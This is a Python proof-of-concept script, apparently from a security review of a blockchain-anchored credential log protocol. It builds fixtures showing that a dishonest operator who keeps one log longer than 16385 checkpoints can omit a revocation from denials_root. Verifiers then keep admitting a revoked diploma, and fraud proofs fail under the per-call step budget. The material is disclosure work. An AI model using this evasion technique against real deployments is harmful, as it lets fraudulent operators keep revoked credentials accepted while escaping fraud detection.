#!/usr/bin/env python3
"""PoC (logs slice): fraud proofs silently stop working once a single 0x14 log exceeds 16385 checkpoints.

`verify_log_fraud._auth_cp` always walks every fraud checkpoint back to genesis_seal_outpoint inside the per-call budget
max_total_0x14_steps = 16384 (it never uses the journal's persisted log-head), while stateful verifiers verify new heads in
O(1) from their persisted log-head.  Handover every <= 4096 checkpoints is only a SHOULD for the (potentially dishonest)
operator.  Result: a dishonest operator that simply keeps one long log can publish a revocation in batch_root yet omit it
from denials_root (Mode 2 'revocation_omission'); stateful verifiers keep ADMITTING the revoked credential and the
Mode 2 proof is refused CHAIN_FRAME_INVALID by every conforming verifier.  Control: same fixture at N=16000 -> fraud proven.
"""
from __future__ import annotations

import argparse
import copy
import sys
import time

ap = argparse.ArgumentParser()
ap.add_argument("--repo", default=str(__import__("pathlib").Path(__file__).resolve().parents[2]))
a = ap.parse_args()
sys.path.insert(0, a.repo + "/tools")
import build_refusal_matrix as rm  # noqa: E402
import build_security_suite as bss  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GEN = rm.GENESIS_MAIN


def h32(label: str) -> str:
    return sl.sha256(f"poc-logs-fraudevade:{label}".encode()).hex()


def kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc-logs-fraudevade:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def spk(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


fx = rm._base_invocation_fixture()
own, role, seal = kp("own"), kp("cred"), kp("seal")
own_pol = {"kind": "key", "pk": own["comp"]}
seal_pol = {"kind": "key", "pk": seal["comp"]}
SEAL_SPK = spk(seal_pol)


def build(N: int) -> dict:
    tag = f"N{N}"
    reg = {"txid": h32(f"{tag}-reg"), "vout": 0}
    name = f"id/poc-evade-{N}"
    pin = {"name": name, "owner_policy": own_pol, "registration": reg, "role_policy": {"m": 1, "pks": [role["xonly"]]}}
    chain = copy.deepcopy(fx["chain"])
    chain.setdefault("blocks", {})
    chain["names"][name] = sv.make_name_history(name, reg, own_pol, {"link": {"cred": role["xonly"]}}, first_height=749000, update_height=749100)
    fund, gen_tx = h32(f"{tag}-fund"), h32(f"{tag}-gen")
    chain["txs"][fund] = {"block_hash": h32(f"{tag}-bf"), "confirmed_height": 749140, "outputs": {"0": {"script_pubkey_hex": spk(own_pol)}}}
    chain["txs"][gen_tx] = {"block_hash": h32(f"{tag}-bg"), "confirmed_height": 749150, "inputs": [rm.make_policy_input(fund, 0, own_pol)],
                            "outputs": {"0": {"script_pubkey_hex": SEAL_SPK}}}
    chain["blocks"][h32(f"{tag}-bf")] = 749140
    chain["blocks"][h32(f"{tag}-bg")] = 749150
    gen_op = {"txid": gen_tx, "vout": 0}
    lid = sl.compute_log_id("main", GEN, "cred", name, reg, gen_op)
    cp_ = {"claims": {"degree": "MSc"}, "credential_kind": "education/diploma", "genesis": GEN, "issued_at": 1795219000, "issuer": pin,
           "lifecycle": "log_tracked", "log_id": lid, "network": "main", "not_before_height": 749100,
           "subject": {"mode": "name", "name_pin": {"name": "id/alice", "owner_policy": fx["_alice_owner_pol"], "registration": fx["_alice_reg"]}},
           "type": "seallink-credential/1"}
    cred = sl.sign_envelope(cp_, [role["sk"]])
    key = f"cred:{sl.object_id(cp_)}|*"
    e1 = sl.log_entry_digest(0x01, sl.content_addr(cred))
    r1, pr1 = sl.build_log_batch_root([e1])
    cp1_p = {"batch_count": 1, "batch_root": r1, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT, "cumulative_entries_count": 1,
             "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GEN, "genesis_seal_outpoint": gen_op, "issuer": pin, "log_id": lid, "network": "main",
             "next_log_policy": seal_pol, "next_log_vout": 1, "prev_log_outpoint": gen_op, "role": "cred", "seq": 1, "terminal": False,
             "type": "seallink-log-checkpoint/1"}
    cp1 = sl.sign_envelope(cp1_p, [role["sk"]])
    h = 749200

    def add(txid: str, prev_op: dict, commit: str, hh: int) -> None:
        bh = h32(f"{tag}-b{hh}")
        chain["txs"][txid] = {"block_hash": bh, "confirmed_height": hh, "inputs": [rm.make_policy_input(prev_op["txid"], prev_op["vout"], seal_pol)],
                              "opreturn_hex": sl.encode_opreturn(0x14, commit).hex(), "outputs": {"1": {"script_pubkey_hex": SEAL_SPK}}}
        chain["txs"][prev_op["txid"]]["outputs"][str(prev_op["vout"])]["spent_by_txid"] = txid
        chain["blocks"][bh] = hh

    tx1 = h32(f"{tag}-cp1")
    add(tx1, gen_op, sl.content_addr(cp1), h)
    prev_op = {"txid": tx1, "vout": 1}
    leaves = [sl.ckpt_leaf(1, sl.checkpoint_state_id(cp1_p))]
    for s in range(2, N - 1):       # unsigned-payload spine (state ids arbitrary but committed as RFC 9162 leaves)
        h += 1
        txid = h32(f"{tag}-s{s}")
        add(txid, prev_op, h32(f"{tag}-c{s}"), h)
        prev_op = {"txid": txid, "vout": 1}
        leaves.append(sl.ckpt_leaf(s, h32(f"{tag}-sid{s}")))
    # cp_{N-1}: honest-looking signed checkpoint (stateful verifier's persisted head)
    h += 1
    cpm_p = {"batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth(leaves).hex(), "cumulative_entries_count": 1,
             "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GEN, "genesis_seal_outpoint": gen_op, "issuer": pin, "log_id": lid, "network": "main",
             "next_log_policy": seal_pol, "next_log_vout": 1, "prev_checkpoint_id": h32(f"{tag}-sid{N-2}"), "prev_log_outpoint": prev_op,
             "role": "cred", "seq": N - 1, "terminal": False, "type": "seallink-log-checkpoint/1"}
    cpm = sl.sign_envelope(cpm_p, [role["sk"]])
    txm = h32(f"{tag}-cpm")
    add(txm, prev_op, sl.content_addr(cpm), h)
    peaks_m = sl.rfc9162_peaks(leaves)
    leaves_n = leaves + [sl.ckpt_leaf(N - 1, sl.checkpoint_state_id(cpm_p))]
    # cp_N: publishes revocation R(cred) in batch_root but OMITS it from denials_root (dishonest split view)
    rev_p = {"denial_key": key, "genesis": GEN, "issued_at": 1795219100, "issuer": pin, "log_id": lid, "network": "main",
             "reason_code": "degree-rescinded", "role": "cred", "state_seq": 1, "type": "seallink-log-revocation/1"}
    rev = sl.sign_envelope(rev_p, [role["sk"]])
    er = sl.log_entry_digest(0x02, sl.content_addr(rev))
    rN, prN = sl.build_log_batch_root([er])
    cpn_p = {"batch_count": 1, "batch_root": rN, "checkpoints_root": sl.rfc9162_mth(leaves_n).hex(), "cumulative_entries_count": 2,
             "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GEN, "genesis_seal_outpoint": gen_op, "issuer": pin, "log_id": lid, "network": "main",
             "next_log_policy": seal_pol, "next_log_vout": 1, "prev_checkpoint_id": sl.checkpoint_state_id(cpm_p),
             "prev_log_outpoint": {"txid": txm, "vout": 1}, "role": "cred", "seq": N, "terminal": False, "type": "seallink-log-checkpoint/1"}
    cpn = sl.sign_envelope(cpn_p, [role["sk"]])
    txn = h32(f"{tag}-cpn")
    h += 1
    add(txn, {"txid": txm, "vout": 1}, sl.content_addr(cpn), h)
    rm.sync_chain_tip(chain, height=h + 5, tip_hash=h32(f"{tag}-tip"))
    chain["blocks"][h32(f"{tag}-tip")] = h + 5
    rm.normalize_chain_fixture(chain, wire_context={"cps": [cp1, cpm, cpn]}, upgrade_witness_w=True, strip_bare_opreturn=True)
    head_m = {"kind": "log-head", "body": {
        "block_hash": chain["txs"][txm]["block_hash"], "checkpoint_id": sl.content_addr(cpm), "checkpoint_object_id": sl.object_id(cpm_p),
        "checkpoint_state_id": sl.checkpoint_state_id(cpm_p), "checkpoint_txid": txm, "checkpoints_peaks": peaks_m,
        "checkpoints_root": cpm_p["checkpoints_root"], "confirmed_height": chain["txs"][txm]["confirmed_height"], "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT, "issuer_name": name, "issuer_registration": reg, "log_id": lid, "max_seq": N - 1,
        "next_log_outpoint": {"txid": txm, "vout": 1}, "next_log_policy": seal_pol, "role": "cred", "terminal": False}}
    fraud = {"type": "seallink-log-fraud/1", "network": "main", "genesis": GEN, "role": "cred", "log_id": lid, "genesis_seal_outpoint": gen_op,
             "fraud_mode": "revocation_omission", "cp_a": cpn, "cp_a_txid": txn, "cp_b": cpn, "cp_b_txid": txn, "revocation": rev,
             "batch_proof": prN[er], "smt_proof": sl.smt_prove({}, key)}
    lctx = {"checkpoint": cp1, "checkpoint_txid": tx1, "head_checkpoint": cpn, "head_checkpoint_txid": txn, "batch_proof": pr1[e1],
            "smt_proof": sl.smt_prove({}, key), "checkpoints_proof": sl.rfc9162_inclusion_proof(leaves_n, 0)}
    return {"chain": chain, "head_m": head_m, "fraud": fraud, "cred": cred, "lctx": lctx, "cpn": cpn, "txn": txn}


ok = True
for N in (16000, 16400):
    t0 = time.time()
    b = build(N)
    j = sv.FencedJournal.from_dict({"journal_id": h32(f"rp-{N}"), "chain_scope": ["main", GEN], "initial_entries": [b["head_m"]]})
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, enforce_schemas=True, require_jsonschema=True)
    ch = sv.ChainView(b["chain"])
    r_head = v.verify_log_checkpoint(b["cpn"], b["txn"], ch, journal=j)
    r_cred = v.verify_credential(b["cred"], None, ch, journal=j, log_ctx=b["lctx"])
    r_fraud = bss.execute_security_case({"id": "poc-fraudevade", "runner": "log_fraud", "module": "core",
                                         "inputs": {"chain": b["chain"], "fraud": b["fraud"],
                                                    "journal": {"journal_id": h32(f"rp2-{N}"), "chain_scope": ["main", GEN], "initial_entries": [b["head_m"]]}}})
    r_fraud_big = bss.execute_security_case({"id": "poc-fraudevade", "runner": "log_fraud", "module": "core",
                                             "inputs": {"chain": b["chain"], "fraud": b["fraud"], "max_total_0x14_steps": 1 << 20}})
    print(f"[N={N}] stateful verifier: head cp_N (revocation in batch_root, omitted from denials_root) -> {(r_head.verdict, r_head.refusal_code)}")
    print(f"[N={N}] stateful verifier: revoked diploma (issued at seq 1)                              -> {(r_cred.verdict, r_cred.refusal_code)}")
    print(f"[N={N}] Mode 2 revocation_omission fraud proof (conforming budget 16384)                 -> {r_fraud}")
    print(f"[N={N}] same proof with max_total_0x14_steps = 2^20 (non-conforming)                     -> {r_fraud_big}   [{time.time()-t0:.1f}s]")
    if N == 16000:
        ok = ok and r_head.verdict == "ADMIT" and r_cred.verdict == "ADMIT" and r_fraud == ("ADMIT", None)
    else:
        ok = ok and r_head.verdict == "ADMIT" and r_cred.verdict == "ADMIT" and r_fraud == ("REFUSE", "CHAIN_FRAME_INVALID") and r_fraud_big == ("ADMIT", None)
print()
print("RESULT: CONFIRMED beyond 16385 checkpoints in one log, Mode 2 fraud is unprovable for every conforming verifier while "
      "stateful verifiers keep admitting the revoked credential (handover cadence is only a SHOULD)" if ok else "RESULT: NOT CONFIRMED")
